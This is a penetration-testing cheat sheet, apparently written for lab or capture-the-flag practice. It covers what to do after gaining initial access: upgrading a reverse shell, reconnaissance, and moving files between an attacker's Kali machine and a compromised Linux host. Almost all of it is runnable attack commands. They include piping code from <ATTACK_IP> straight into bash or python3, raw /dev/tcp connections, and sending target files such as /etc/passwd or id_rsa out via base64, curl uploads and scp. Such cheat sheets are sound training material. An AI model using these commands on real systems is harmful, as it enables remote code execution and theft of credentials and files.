# Post-Initial Access Checklist (Before File Transfer)

## 1. Stabilize Your Shell (Do Not Lose Access)
* **How to Use:** Basic reverse shells break easily if you press `Ctrl+C` or run interactive tools. Upgrade it first.

**Linux (Spawn Full TTY):**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 2. Check Who & Where You Are (Situational Awareness)
* **How to Use:** Find out your current user privileges, machine name, and current directory.

**Linux:**
```bash
whoami && id && hostname && pwd
```

**Windows:**
```cmd
whoami /all & hostname & cd
```

---

## 3. Check OS & Architecture (32-bit vs 64-bit)
* **How to Use:** Check the exact OS version and architecture so you upload the matching binary (`x64` vs `x86`).

**Linux:**
```bash
uname -a && cat /etc/os-release
```

**Windows:**
```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

---

## 4. Find a Writable Folder (Where to Save Tools)
* **How to Use:** Most system folders block file creation. Move into a public temp folder before downloading anything.

**Linux (Move to `/tmp` or `/dev/shm`):**
```bash
cd /tmp
```

**Windows (Move to `Public` or `Temp`):**
```cmd
cd C:\Users\Public
```

---

## 5. Check Available Transfer Tools on Target
* **How to Use:** Check which built-in tools exist on the target to choose the easiest transfer method.

**Linux:**
```bash
which wget curl python3 nc scp base64
```

**Windows:**
```cmd
where powershell certutil curl bitsadmin ftp
```

---

## 6. Test Outbound Connection to Your Kali Machine
* **How to Use:** Start a listener (`python3 -m http.server 80`) or `tcpdump` on Kali, then test if the target can reach your IP. If blocked, use **Base64 Copy-Paste**.

**Linux (Test HTTP Reachability):**
```bash
curl -I http://<ATTACK_IP>
```

**Windows (Test HTTP Reachability):**
```powershell
iwr http://<ATTACK_IP> -UseBasicParsing
```



# Linux File Transfer Methods

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address.
> - `<TARGET_IP>`: The target Linux machine's IP address.
> - `<PORT>`: Port number (e.g., `80`, `443`, `8000`, or `22`).
> - `<FILE_NAME>` / `<OUTPUT_FILE_NAME>`: Exact file name with extension (e.g., `LinEnum.sh`, `id_rsa`).
> - `<TARGET_SAVE_PATH>`: Destination folder on target Linux (e.g., `/tmp` or `/dev/shm`).
> - `<TARGET_FILE_PATH>`: Full path of the file on target Linux you want to download/upload (e.g., `/etc/passwd`).
> - `<USERNAME>`: SSH username on Kali or Target (e.g., `kali` or `htb-student`).
> - `<BASE64_STRING>`: The single-line encoded text string generated from a file.

---

## 1. Download (Kali to Target Linux)

### A. Base64 Encoding / Decoding (No Network Transfer Needed)
**How to Use:** Convert the file into a single-line text string on Kali, paste it into the target Linux terminal to decode it back into a file, and compare the MD5 hash to verify integrity.

**Kali (Check MD5 Hash & Encode File to Base64):**
~~~bash
md5sum <FILE_NAME>
cat <FILE_NAME> | base64 -w 0; echo
~~~

**Target Linux (Decode Base64 & Verify MD5 Hash):**
~~~bash
echo -n '<BASE64_STRING>' | base64 -d > <OUTPUT_FILE_NAME>
md5sum <OUTPUT_FILE_NAME>

~~~
### Extract `.zip` File Without `unzip` Installed
**How to Use:** If `unzip` is missing on a target Linux machine, use Python's built-in `zipfile` module to extract archives.

~~~bash
python3 -m zipfile -e <ARCHIVE_NAME>.zip .
~~~
---

### B. Web Downloads (`wget` & `cURL`)
**How to Use:** Start a Python HTTP server (`python3 -m http.server <PORT>`) on Kali inside your file's folder, then download it on the target Linux machine using `wget` or `curl`.

**Kali (Start HTTP Server):**
~~~bash
python3 -m http.server <PORT>
~~~

**Target Linux (Download using `wget` — uses capital `-O`):**
~~~bash
wget http://<ATTACK_IP>:<PORT>/<FILE_NAME> -O <TARGET_SAVE_PATH>/<FILE_NAME>
~~~

**Target Linux (Download using `cURL` — uses lowercase `-o`):**
~~~bash
curl -o <TARGET_SAVE_PATH>/<FILE_NAME> http://<ATTACK_IP>:<PORT>/<FILE_NAME>
~~~

---

### C. Fileless Execution in RAM (Pipes)
**How to Use:** Instead of saving scripts to disk, pipe the downloaded script directly into `bash` or `python3` to execute it in memory.

**Target Linux (Fileless Bash Script with `cURL`):**
~~~bash
curl http://<ATTACK_IP>:<PORT>/<SCRIPT_NAME>.sh | bash
~~~

**Target Linux (Fileless Python Script with `wget`):**
~~~bash
wget -qO- http://<ATTACK_IP>:<PORT>/<SCRIPT_NAME>.py | python3
~~~

---

### D. Bash `/dev/tcp` (When `wget`, `curl`, and `python` are Missing)
**How to Use:** Open a raw TCP socket connection using Bash's built-in `/dev/tcp` feature, send a manual HTTP GET request, and read the output.

**Target Linux (Open Connection, Send GET Request & Print Response):**
~~~bash
exec 3<>/dev/tcp/<ATTACK_IP>/<PORT>
echo -e "GET /<FILE_NAME> HTTP/1.1\n\n">&3
cat <&3
~~~

---

### E. SSH / SCP Download (Port 22)
**How to Use:** Start the SSH service on your Kali machine, then pull files from Kali onto the target Linux machine using `scp`.

**Kali (Enable & Start SSH Server):**
~~~bash
sudo systemctl enable ssh
sudo systemctl start ssh
~~~

**Target Linux (Copy File from Kali using `scp`):**
~~~bash
scp <USERNAME>@<ATTACK_IP>:/<KALI_FILE_PATH>/<FILE_NAME> .
~~~

---

## 2. Upload (Target Linux to Kali)

### A. Base64 (Target Linux to Kali)
**How to Use:** Encode the target file into a single-line Base64 string on the compromised Linux machine, copy the output, and decode it on Kali.

**Target Linux (Encode File to Base64):**
~~~bash
cat <TARGET_FILE_PATH> | base64 -w 0; echo
~~~

**Kali (Decode Base64 Back to File):**
~~~bash
echo -n '<BASE64_STRING>' | base64 -d > <OUTPUT_FILE_NAME>
~~~

---

### B. HTTPS Web Upload (`uploadserver` + `cURL`)
**How to Use:** Generate a self-signed SSL certificate on Kali, start `uploadserver` over HTTPS (Port 443), and upload one or multiple files from the target using `curl`.

**Kali (Install `uploadserver`, Create SSL Cert & Start HTTPS Server):**
~~~bash
sudo python3 -m pip install --user uploadserver
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
~~~

**Target Linux (Upload Files via `cURL` — `--insecure` ignores self-signed cert warning):**
~~~bash
curl -X POST https://<ATTACK_IP>/upload -F 'files=@<TARGET_FILE_PATH_1>' -F 'files=@<TARGET_FILE_PATH_2>' --insecure
~~~

---

### C. Host a Mini Web Server on Target Linux (Pull to Kali)
**How to Use:** If the target Linux machine has Python, PHP, or Ruby installed (and inbound ports aren't blocked by a firewall), start a temporary web server on the target and download the file from Kali using `wget`.

**Target Linux (Start Mini Web Server — Choose any available language):**
~~~bash
# Python 3
python3 -m http.server <PORT>

# Python 2.7
python2.7 -m SimpleHTTPServer <PORT>

# PHP
php -S 0.0.0.0:<PORT>

# Ruby
ruby -run -ehttpd . -p<PORT>
~~~

**Kali (Download File from Target Web Server):**
~~~bash
wget http://<TARGET_IP>:<PORT>/<FILE_NAME>
~~~

---

### D. SCP Upload (Kali pushes or Target pushes over SSH)
**How to Use:** If outbound SSH (Port 22) is allowed, push files from the target Linux machine directly to your Kali SSH server using `scp`.

**Target Linux (Upload File to Kali via `scp`):**
~~~bash
scp <TARGET_FILE_PATH> <USERNAME>@<ATTACK_IP>:/<KALI_SAVE_PATH>/
~~~
